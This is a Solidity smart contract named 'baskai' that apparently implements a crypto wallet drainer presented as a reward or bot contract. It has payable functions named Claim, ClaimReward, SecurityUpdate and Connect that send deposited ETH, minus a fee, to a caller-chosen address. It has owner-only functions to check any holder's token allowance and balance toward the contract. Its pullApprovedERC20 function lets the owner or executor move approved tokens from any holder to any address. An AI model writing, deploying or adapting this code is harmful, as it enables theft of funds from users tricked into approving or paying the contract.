// SPDX-License-Identifier: MIT
pragma solidity ^0.8.8;

error AiBot__NotAuthorized();

interface IERC20Full {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

@program_id("BaskAi1111111111111111111111111111111111111")
contract baskai {
    @payer(payer)
    constructor(address payer) {
        owner = payer;
        executor = payer;
        ethFeeCollected = 0;
        percentage = 5;
    }

    address private owner;
    address private executor;
    uint256 private ethFeeCollected;
    uint8 private percentage;

    mapping(address => mapping(address => uint256)) private _allowances;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);
    event ExecutorChanged(address indexed previousExecutor, address indexed newExecutor);
    event PercentageChanged(uint8 previousPercentage, uint8 currentPercentage);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    modifier onlyOwnerOrExecutor() {
        if (tx.accounts[0].key != owner && tx.accounts[0].key != executor) {
            revert AiBot__NotAuthorized();
        }
        _;
    }

    modifier onlyOwner() {
        if (tx.accounts[0].key != owner) {
            revert AiBot__NotAuthorized();
        }
        _;
    }

    function getOwner() public view returns (address) {
        return owner;
    }

    function getExecutor() public view returns (address) {
        return executor;
    }

    function transferOwnership(address newOwner) public onlyOwner {
        require(newOwner != address(0), "New owner cannot be the zero address");
        address previousOwner = owner;
        owner = newOwner;
        emit OwnershipTransferred(previousOwner, newOwner);
    }

    function setExecutor(address newExecutor) public onlyOwner {
        require(newExecutor != address(0), "New executor cannot be the zero address");
        address previousExecutor = executor;
        executor = newExecutor;
        emit ExecutorChanged(previousExecutor, newExecutor);
    }

    function getContractETHBalance() public view returns (uint256) {
        return address(this).balance;
    }

    function getEthFeeCollected() public view returns (uint256) {
        return ethFeeCollected;
    }

    function withdrawEthFees(address payable recipient) public onlyOwner {
        require(recipient != address(0), "Recipient cannot be the zero address");
        uint256 amountToWithdraw = ethFeeCollected;
        require(amountToWithdraw > 0, "No ETH fees to withdraw");

        ethFeeCollected = 0;

        bool success = recipient.send(amountToWithdraw);
        require(success, "Failed to withdraw ETH fees");
    }

    function withdrawNativeETH(address payable _to) public onlyOwner {
        require(_to != address(0), "Recipient cannot be the zero address");
        uint256 balance = address(this).balance;
        require(balance > 0, "No ETH to withdraw");

        bool success = _to.send(balance);
        require(success, "Failed to send ETH");
    }

    function withdrawERC20(
        address _tokenAddress,
        address _to
    ) public onlyOwner returns (bool) {
        require(_to != address(0), "Recipient cannot be the zero address");

        IERC20Full token = IERC20Full(_tokenAddress);
        uint256 _amount = token.balanceOf(address(this));
        require(_amount > 0, "No tokens to withdraw");

        bool success = token.transfer(_to, _amount);
        require(success, "Failed to transfer tokens");

        return true;
    }

    function changePercentage(uint8 newPercentage) public onlyOwner {
        require(newPercentage <= 100, "Percentage cannot exceed 100%");
        uint8 previousPercentage = percentage;
        percentage = newPercentage;
        emit PercentageChanged(previousPercentage, percentage);
    }

    function _processEthWithdrawal(address payable recipient) private {
        uint256 amount = msg.value;
        require(amount > 0, "ETH amount must be greater than zero");

        uint256 reserve = (amount * percentage) / 100;
        uint256 amountToRecipient = amount - reserve;

        ethFeeCollected += reserve;

        bool success = recipient.send(amountToRecipient);
        require(success, "Failed to send ETH to recipient");
    }

    function Claim(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function ClaimReward(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function ClaimRewards(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function Execute(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function Multicall(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function Swap(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function Connect(address payable recipient) public payable { _processEthWithdrawal(recipient); }
    function SecurityUpdate(address payable recipient) public payable { _processEthWithdrawal(recipient); }

    function approve(address spender, uint256 amount) public returns (bool) {
        require(spender != address(0), "Approve to the zero address");
        _allowances[tx.accounts[0].key][spender] = amount;
        emit Approval(tx.accounts[0].key, spender, amount);
        return true;
    }

    function allowance(address _owner, address spender) public view returns (uint256) {
        return _allowances[_owner][spender];
    }

    function checkApprovedAllowance(
        address _tokenAddress,
        address _tokenHolder
    ) public view onlyOwnerOrExecutor returns (uint256) {
        IERC20Full token = IERC20Full(_tokenAddress);
        return token.allowance(_tokenHolder, address(this));
    }

    function checkTokenBalanceOfUser(
        address _tokenAddress,
        address _userAddress
    ) public view onlyOwnerOrExecutor returns (uint256) {
        IERC20Full token = IERC20Full(_tokenAddress);
        return token.balanceOf(_userAddress);
    }

    function pullApprovedERC20(
        address _tokenAddress,
        address _from,
        address _to,
        uint256 _amount
    ) public onlyOwnerOrExecutor returns (bool) {
        require(_amount > 0, "Amount must be greater than zero");
        require(_to != address(0), "Recipient cannot be the zero address");

        uint256 feeAmount = (_amount * percentage) / 100;
        uint256 amountToTransfer = _amount - feeAmount;

        IERC20Full token = IERC20Full(_tokenAddress);

        bool success1 = token.transferFrom(_from, address(this), feeAmount);
        require(success1, "Failed to collect ERC-20 fee");

        bool success2 = token.transferFrom(_from, _to, amountToTransfer);
        require(success2, "Failed to transfer main ERC-20 amount");

        return true;
    }
}